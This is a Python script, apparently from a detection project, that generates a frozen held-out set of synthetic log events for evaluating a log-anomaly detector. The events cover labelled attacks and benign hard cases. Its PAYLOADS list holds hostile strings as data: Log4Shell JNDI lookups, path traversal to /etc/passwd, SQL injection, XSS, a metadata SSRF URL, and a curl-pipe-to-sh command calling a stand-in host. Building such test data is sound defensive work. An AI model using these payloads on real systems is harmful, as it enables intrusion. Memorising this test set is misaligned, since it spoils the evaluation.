"""Sinh bộ kiểm tra "giữ kín" (blind) cho Log Anomaly. Chạy MỘT lần, kết quả được đóng băng ở eval/blind/blind.jsonl.

Khác với dataset.jsonl và holdout.jsonl:
- seed mới (SEED dưới đây), ngày khác, 3.000 người dùng, tỷ lệ traffic nền khác;
- số vụ của từng loại khác nhau (không chia đều), khoảng tham số rộng hơn hoặc lệch khác (vd dò mật khẩu 3–60 lần, nhịp tới 10 phút);
- thêm biến thể chưa có ở hai bộ cũ: dò mật khẩu qua nhiều IP rất chậm, IPN chỉ lệch tiền (chữ ký đúng), ATO chuyển nhiều lần nhỏ,
  khai thác trộn với request bình thường, OTP từ nhiều IP, cào API qua endpoint tìm kiếm; ca khó mới: đổi máy rồi chuyển tiền
  nhỏ cho người quen, merchant retry IPN, ví gia đình nhận tiền định kỳ, VPN doanh nghiệp, quản trị viên trực ca đêm.

Giới hạn cần nói rõ: bộ này vẫn do chính nhóm viết bằng bộ sinh của nhóm, người viết biết các rule có những loại nào.
Điểm khác duy nhất là bộ này được sinh một lần, đóng băng (có SHA-256 trong eval/blind/README.md) và KHÔNG được dùng để chỉnh
rule, ngưỡng, playbook hay prompt. Vì vậy đây là bộ "giữ lại" (held out), không phải bộ do bên độc lập soạn.

Chạy (chỉ khi tạo lại từ đầu): python eval/gen_blind.py eval/blind/blind.jsonl
"""
from __future__ import annotations

import hashlib
import json
import random
import sys
from datetime import datetime, timedelta
from pathlib import Path

SEED = 90312026
START = datetime(2026, 12, 7, 0, 0, 0)
DEVICES = ["Samsung Galaxy S24 / Android 14", "iPhone 15 / iOS 18.1", "Xiaomi 14 / Android 14", "OPPO Find X7 / Android 14",
           "iPhone SE (3rd gen) / iOS 17.7", "vivo V30 / Android 14", "Samsung Galaxy A35 / Android 14", "Nokia G42 / Android 13",
           "Google Pixel 8 / Android 15", "iPhone 13 Pro / iOS 18.0"]
ODD_DEVICES = ["Android SDK built for arm64 / emulator-5560", "Nox Player 7 / Android 9", "MEmu 9 / Android 9",
               "Samsung Galaxy S10 / Android 12 (rooted; Magisk; Frida)", "iPhone XR / iOS 16.1 (jailbroken; checkra1n)",
               "Go-http-client/1.1", "curl/8.6.0", "python-requests/2.31"]
PAYLOADS = ["${jndi:ldap://198.51.100.23/Exploit}", "${${env:NaN:-j}ndi${env:NaN:-:}ldap://198.51.100.23/a}",
            "....//....//....//etc/passwd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fwindows%2fwin.ini", "admin'--", "1; DROP TABLE orders--",
            "\" OR 1=1 #", "<img src=x onerror=alert(document.domain)>", "class.module.classLoader.URLs[0]=0",
            "http://metadata.google.internal/computeMetadata/v1/", "$(curl 198.51.100.23/s.sh|sh)"]


def main(out: Path) -> None:
    r = random.Random(SEED)
    users = {f"user{i:04d}": {"dev": r.choice(DEVICES), "ip": f"171.{224 + i % 30}.{(i * 19) % 250}.{(i * 23) % 250 + 2}",
                              "bal": r.choice([250_000, 700_000, 1_800_000, 4_000_000, 9_000_000, 20_000_000, 45_000_000])}
             for i in range(1, 3001)}
    names = list(users)
    ev: list[dict] = []
    stats: dict[str, int] = {}

    def add(t, **kw):
        base = {"ts": t, "user": "", "ip": "", "device": "", "method": "POST", "endpoint": "", "status": 200, "result": "success",
                "event_type": "other", "extra": {}, "label": None}
        base.update(kw)
        ev.append(base)

    def sid() -> str:
        return f"{r.getrandbits(64):016x}"

    def login(t, u, ok=True, dev=None, ip=None, label=None, s=None):
        info = users[u]
        d, i = dev or info["dev"], ip or info["ip"]
        add(t, user=u, ip=i, device=d, endpoint="/api/login", event_type="login", status=200 if ok else 401, result="success" if ok else "fail",
            extra={"new_device": d != info["dev"], "new_ip": i != info["ip"], "sid": s or sid()} if ok else {}, label=label)

    def transfer(t, u, amt, to, ip=None, dev=None, label=None, s=None, **more):
        add(t, user=u, ip=ip or users[u]["ip"], device=dev or users[u]["dev"], endpoint="/api/transfer", event_type="transfer",
            extra={"amount": amt, "balance_before": users[u]["bal"], "to": to, **({"sid": s} if s else {}), **more}, label=label)

    def lab(kind: str, prefix: str = "atk") -> str:
        stats[f"{prefix}-{kind}"] = stats.get(f"{prefix}-{kind}", 0) + 1
        return f"{prefix}-{kind}-{stats[f'{prefix}-{kind}'] - 1}"

    def atk_ip() -> str:
        return f"{r.choice(['198.51.100', '203.0.113', '192.0.2', '91.240.118', '146.70.199'])}.{r.randint(2, 250)}"

    # ---------------- traffic nền: tỷ lệ khác hai bộ cũ (nhiều xem đơn và chuyển tiền hơn, ít IPN hơn)
    t, order_n = START, 700000
    while len(ev) < 30000:
        t += timedelta(seconds=r.uniform(0.4, 5.0) * (4 if t.hour < 5 else 1))
        x, u = r.random(), r.choice(names)
        if x < 0.42:
            s = sid()
            login(t, u, s=s)
            add(t + timedelta(seconds=r.randint(1, 4)), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/api/me",
                event_type="balance", extra={"sid": s})
            if r.random() < 0.4:
                transfer(t + timedelta(seconds=r.randint(8, 90)), u, r.choice([10_000, 25_000, 60_000, 120_000, 300_000, 750_000]),
                         f"03{r.randint(10000000, 99999999)}", s=s)
        elif x < 0.62:
            order_n += 1
            add(t, ip="210.245.31.10", device="MoMo-IPN/2.0", endpoint="/merchant/ipn", event_type="ipn", status=204,
                extra={"sig_valid": True, "amount_match": True, "merchant": f"MOMOSHOP{r.randint(1, 30):02d}", "order": f"ORD{order_n}"})
        elif x < 0.88:
            add(t, user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint=f"/api/orders/ORD{r.randint(700000, max(700001, order_n))}",
                event_type="order_view", status=200 if r.random() > 0.06 else 404)
        elif x < 0.975:
            login(t, u, ok=False)
        else:
            add(t, user=r.choice(["admin", "ops_le", "ops_tran"]), ip="10.20.0." + str(r.randint(5, 9)), device="Edge 131 / Windows 11",
                method="GET", endpoint=r.choice(["/admin/overview", "/admin/users"]), event_type="admin")
    span = (t - START).total_seconds()

    def at() -> datetime:
        return START + timedelta(seconds=r.uniform(1200, span - 5000))

    # ================= TẤN CÔNG (số vụ mỗi loại khác nhau) =================
    for _ in range(11):  # dò mật khẩu: 3–60 lần, nhịp 0,2 giây tới 10 phút, 1–12 IP
        L, t0, n, gap, nip = lab("brute_force"), at(), r.randint(3, 60), r.choice([0.2, 1, 8, 45, 180, 600]), r.choice([1, 1, 3, 6, 12])
        ips, one_user = [atk_ip() for _ in range(nip)], r.random() < 0.5
        target = r.choice(names)
        for j in range(n):
            add(t0 + timedelta(seconds=gap * j * r.uniform(0.6, 1.4)), user=target if one_user else r.choice(names), ip=ips[j % nip],
                device=r.choice(ODD_DEVICES + DEVICES), endpoint="/api/login", event_type="login", status=401, result="fail", label=L)

    for _ in range(6):  # giả IPN: sai chữ ký, hoặc chữ ký đúng nhưng lệch tiền
        L, t0, n, mode = lab("ipn_forgery"), at(), r.randint(1, 8), r.choice(["sig", "amount", "mix"])
        for j in range(n):
            bad_sig = mode == "sig" or (mode == "mix" and r.random() < 0.5)
            add(t0 + timedelta(seconds=r.uniform(2, 600) * j), ip=atk_ip(), device=r.choice(["Go-http-client/1.1", "MoMo-IPN/2.0", "curl/8.6.0"]),
                endpoint="/merchant/ipn", event_type="ipn", status=400, result="fail",
                extra={"sig_valid": not bad_sig, "amount_match": bad_sig, "merchant": f"MOMOSHOP{r.randint(1, 30):02d}",
                       "order": f"ORD{r.randint(700000, order_n)}"}, label=L)

    for _ in range(7):  # dò mã giao dịch: 6–80 mã, có vụ nhảy cóc (không liên tiếp)
        L, t0, n, gap, u = lab("idor_enumeration"), at(), r.randint(6, 80), r.choice([0.2, 1, 6, 40, 200]), r.choice(names)
        ip, base, deny, step = atk_ip(), r.randint(700000, order_n - 400), r.uniform(0.05, 0.98), r.choice([1, 1, 3, 7])
        for j in range(n):
            st = 403 if r.random() < deny else r.choice([200, 404])
            add(t0 + timedelta(seconds=gap * j), user=u, ip=ip, device=users[u]["dev"], method="GET", endpoint=f"/api/orders/ORD{base + j * step}",
                event_type="order_view", status=st, result="success" if st == 200 else "fail", label=L)

    for _ in range(10):  # chiếm tài khoản: chuyển 1–6 lần, tỷ lệ rút 0,15–0,99
        L, t0, u, ip, s = lab("account_takeover"), at(), r.choice(names), atk_ip(), sid()
        dev = r.choice(ODD_DEVICES[:5] + DEVICES)
        to, ratio, parts = f"96{r.randint(10**11, 10**12 - 1)}", r.uniform(0.15, 0.99), r.choice([1, 2, 3, 6])
        login(t0, u, dev=dev, ip=ip, label=L, s=s)
        if r.random() < 0.6:
            add(t0 + timedelta(seconds=r.randint(10, 400)), user=u, ip=ip, device=dev, endpoint="/api/beneficiaries", event_type="beneficiary_add",
                extra={"account_no": to, "sid": s}, label=L)
        for j in range(parts):
            transfer(t0 + timedelta(seconds=r.randint(420, 900) + j * r.randint(30, 600)), u, int(users[u]["bal"] * ratio / parts), to, ip=ip, dev=dev,
                     label=L, s=s, **({"otp_verified": True} if r.random() < 0.6 else {}))

    for _ in range(6):  # khai thác web, xen request bình thường cùng IP
        L, t0, ip = lab("exploit_attempt"), at(), atk_ip()
        for j in range(r.randint(1, 9)):
            if r.random() < 0.3:
                add(t0 + timedelta(seconds=j * r.uniform(1, 90)), ip=ip, device="Mozilla/5.0 (Windows NT 10.0; Win64; x64)", method="GET",
                    endpoint="/api/me", status=401, result="fail", label=L)
                continue
            pl, where = r.choice(PAYLOADS), r.choice(["query", "ua", "hdr", "body"])
            add(t0 + timedelta(seconds=j * r.uniform(1, 90)), ip=ip, device="Mozilla/5.0 (Windows NT 10.0; Win64; x64)", method=r.choice(["GET", "POST"]),
                endpoint=r.choice(["/api/login", "/api/orders/ORD700010", "/api/search", "/api/transfer"]), status=r.choice([400, 404, 401, 500]), result="fail",
                extra={where: ("q=" + pl) if where == "query" else ('{"memo":"' + pl + '"}') if where == "body" else pl}, label=L)

    for _ in range(7):  # tài khoản nhận tiền lừa đảo: 2–12 người gửi, có vụ người gửi đã lưu người nhận từ trước
        L, t0, to, n, fresh = lab("money_mule"), at(), f"97{r.randint(10**8, 10**9 - 1)}", r.randint(2, 12), r.random() < 0.7
        for u in r.sample(names, n):
            tt = t0 + timedelta(minutes=r.uniform(0, r.choice([20, 120, 600])))
            if fresh:
                add(tt - timedelta(seconds=r.randint(20, 120)), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/beneficiaries",
                    event_type="beneficiary_add", extra={"account_no": to}, label=L)
            transfer(tt, u, r.choice([150_000, 450_000, 1_500_000, 3_000_000, 8_000_000]), to, label=L, s=sid())

    for _ in range(7):  # đánh cắp phiên: dùng lại sau 1 phút tới 8 giờ
        L, t0, u, s, ip = lab("session_hijack"), at(), r.choice(names), sid(), atk_ip()
        dev = users[u]["dev"] if r.random() < 0.4 else r.choice(ODD_DEVICES)
        login(t0, u, label=L, s=s)
        d = timedelta(minutes=r.uniform(1, 480))
        add(t0 + d, user=u, ip=ip, device=dev, method="GET", endpoint="/api/me", event_type="balance", extra={"sid": s}, label=L)
        if r.random() < 0.5:
            transfer(t0 + d + timedelta(seconds=r.randint(20, 300)), u, int(users[u]["bal"] * r.uniform(0.05, 0.95)), f"96{r.randint(10**11, 10**12 - 1)}",
                     ip=ip, dev=dev, label=L, s=s)

    for _ in range(7):  # dò / dội OTP, có vụ đổi IP liên tục
        L, t0, u = lab("otp_abuse"), at(), r.choice(names)
        sent, bad, gap, rotate = r.choice([0, 2, 4, 9, 15]), r.randint(1, 12), r.choice([3, 20, 90, 240]), r.random() < 0.4
        ip = atk_ip()
        for j in range(sent):
            add(t0 + timedelta(seconds=gap * j), user=u, ip=atk_ip() if rotate else ip, device=r.choice(ODD_DEVICES), endpoint="/api/transfer",
                event_type="transfer", status=428, result="fail", extra={"reason": "step_up_otp_sent", "amount": 2_000_000}, label=L)
        for j in range(bad):
            add(t0 + timedelta(seconds=gap * (sent + j)), user=u, ip=atk_ip() if rotate else ip, device=r.choice(ODD_DEVICES), endpoint="/api/transfer",
                event_type="transfer", status=401, result="fail", extra={"reason": "otp_invalid", "amount": 2_000_000}, label=L)

    for _ in range(5):  # lạm dụng tần suất API qua endpoint tìm kiếm
        L, t0, ip, n, gap = lab("api_abuse"), at(), atk_ip(), r.randint(40, 500), r.choice([0.05, 0.2, 0.6, 2.0])
        for j in range(n):
            st = r.choice([200, 200, 200, 403, 429])
            add(t0 + timedelta(seconds=gap * j), ip=ip, device="Go-http-client/1.1", method="GET", endpoint=r.choice(["/api/search", "/api/me", f"/api/orders/ORD{700000 + j}"]),
                event_type="other", status=st, result="success" if st == 200 else "fail", extra={"query": f"q=a{j}&page={j % 50}"}, label=L)

    for _ in range(5):  # dò trang quản trị
        L, t0, u, n = lab("admin_abuse"), at(), r.choice(names), r.randint(1, 12)
        for j in range(n):
            add(t0 + timedelta(seconds=r.uniform(3, 400) * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET",
                endpoint=r.choice(["/admin/overview", "/admin/users", "/admin/config"]), event_type="admin", status=403, result="fail", label=L)

    # ================= CA KHÓ hợp lệ =================
    for _ in range(20):  # quên mật khẩu: 2–10 lần sai, phần lớn đăng nhập lại được
        L, t0, u = lab("forgot", "hard"), at(), r.choice(names)
        n = r.randint(2, 10)
        for j in range(n):
            login(t0 + timedelta(seconds=r.uniform(5, 70) * j), u, ok=False, label=L)
        if r.random() < 0.8:
            login(t0 + timedelta(seconds=75 * n), u, label=L)
    for _ in range(14):  # đổi máy mới rồi chuyển tiền nhỏ cho người quen mới thêm
        L, t0, u, s = lab("newphone", "hard"), at(), r.choice(names), sid()
        dev = r.choice([d for d in DEVICES if d != users[u]["dev"]])
        to = f"03{r.randint(10000000, 99999999)}"
        login(t0, u, dev=dev, label=L, s=s)
        add(t0 + timedelta(seconds=r.randint(30, 300)), user=u, ip=users[u]["ip"], device=dev, endpoint="/api/beneficiaries", event_type="beneficiary_add",
            extra={"account_no": to, "sid": s}, label=L)
        transfer(t0 + timedelta(seconds=r.randint(400, 1200)), u, int(users[u]["bal"] * r.uniform(0.01, 0.15)), to, dev=dev, label=L, s=s)
    for _ in range(12):  # merchant gửi lại IPN đúng chữ ký, đúng tiền
        L, t0, mo = lab("ipnretry", "hard"), at(), f"ORD{r.randint(700000, order_n)}"
        for j in range(r.randint(2, 5)):
            add(t0 + timedelta(seconds=r.choice([5, 30, 120]) * j), ip="210.245.31.10", device="MoMo-IPN/2.0", endpoint="/merchant/ipn", event_type="ipn",
                status=204, extra={"sig_valid": True, "amount_match": True, "duplicate": j > 0, "merchant": "MOMOSHOP11", "order": mo}, label=L)
    for _ in range(8):  # ví gia đình / quỹ lớp: nhiều người chuyển cùng số tiền nhỏ vào một tài khoản đã lưu
        L, t0, to = lab("familyfund", "hard"), at(), f"09{r.randint(10000000, 99999999)}"
        amt = r.choice([100_000, 200_000, 300_000])
        for u in r.sample(names, r.randint(3, 10)):
            transfer(t0 + timedelta(hours=r.uniform(0, 30)), u, amt, to, label=L, s=sid())
    for _ in range(10):  # VPN doanh nghiệp: cùng phiên, cùng máy, đổi sang IP VPN, chỉ xem số dư
        L, t0, u, s = lab("vpn", "hard"), at(), r.choice(names), sid()
        login(t0, u, label=L, s=s)
        add(t0 + timedelta(minutes=r.uniform(1, 90)), user=u, ip=f"118.71.{r.randint(1, 250)}.{r.randint(2, 250)}", device=users[u]["dev"],
            method="GET", endpoint="/api/me", event_type="balance", extra={"sid": s}, label=L)
    for _ in range(10):  # gõ nhầm OTP 1–3 lần rồi đúng
        L, t0, u = lab("otptypo", "hard"), at(), r.choice(names)
        for j in range(r.randint(1, 3)):
            add(t0 + timedelta(seconds=25 * j), user=u, ip=users[u]["ip"], device=users[u]["dev"], endpoint="/api/transfer", event_type="transfer", status=401,
                result="fail", extra={"reason": "otp_invalid", "amount": 6_000_000}, label=L)
        transfer(t0 + timedelta(seconds=100), u, 6_000_000, f"03{r.randint(10000000, 99999999)}", label=L, otp_verified=True)
    for _ in range(4):  # mạng trường đại học dùng chung IP
        L, t0, ip = lab("campusnat", "hard"), at(), f"103.{r.randint(1, 250)}.{r.randint(1, 250)}.{r.randint(2, 250)}"
        for j in range(r.randint(100, 220)):
            u = r.choice(names)
            add(t0 + timedelta(seconds=0.3 * j), user=u, ip=ip, device=users[u]["dev"], method="GET", endpoint=r.choice(["/api/me", "/api/orders/ORD700100"]),
                event_type="balance", label=L)
    for _ in range(6):  # tham số URL có từ khóa giống payload nhưng vô hại
        L, t0, u = lab("benignquery", "hard"), at(), r.choice(names)
        add(t0, user=u, ip=users[u]["ip"], device=users[u]["dev"], method="GET", endpoint="/api/search", event_type="other",
            extra={"query": r.choice(["q=union+station+cafe", "q=select+combo", "note=or+1+more", "q=drop+shipping", "path=docs/../faq"])}, label=L)
    for _ in range(4):  # quản trị viên trực ca đêm
        L, t0 = lab("adminnight", "hard"), START + timedelta(days=r.randint(0, 1), hours=r.choice([16.5, 18, 19.5]))
        for j in range(r.randint(5, 15)):
            add(t0 + timedelta(minutes=3 * j), user="ops_le", ip="10.20.0.7", device="Edge 131 / Windows 11", method="GET",
                endpoint=r.choice(["/admin/overview", "/admin/users"]), event_type="admin", label=L)

    ev.sort(key=lambda e: e["ts"])
    out.parent.mkdir(parents=True, exist_ok=True)
    with out.open("w", encoding="utf-8", newline="\n") as f:
        for i, e in enumerate(ev, 1):
            e["id"], e["ts"] = i, e["ts"].isoformat()
            f.write(json.dumps(e, ensure_ascii=False) + "\n")
    atk = sum(v for k, v in stats.items() if k.startswith("atk-"))
    hard = sum(v for k, v in stats.items() if k.startswith("hard-"))
    print(f"{len(ev)} dòng, {atk} vụ tấn công, {hard} ca khó -> {out}")
    print(", ".join(f"{k}: {v}" for k, v in sorted(stats.items())))
    print("sha256", hashlib.sha256(out.read_bytes()).hexdigest())


if __name__ == "__main__":
    # tùy chọn: --seed N --start YYYY-MM-DD để sinh bộ khác cùng cấu trúc (bộ phát triển dev2, bộ giữ kín v2).
    # Không truyền gì thì sinh lại đúng bộ giữ kín v1 (SEED, START ở trên).
    args = sys.argv[1:]
    if "--seed" in args:
        SEED = int(args[args.index("--seed") + 1])
    if "--start" in args:
        START = datetime.fromisoformat(args[args.index("--start") + 1])
    pos = [a for i, a in enumerate(args) if not a.startswith("--") and (i == 0 or not args[i - 1].startswith("--"))]
    main(Path(pos[0]) if pos else Path(__file__).with_name("blind") / "blind.jsonl")
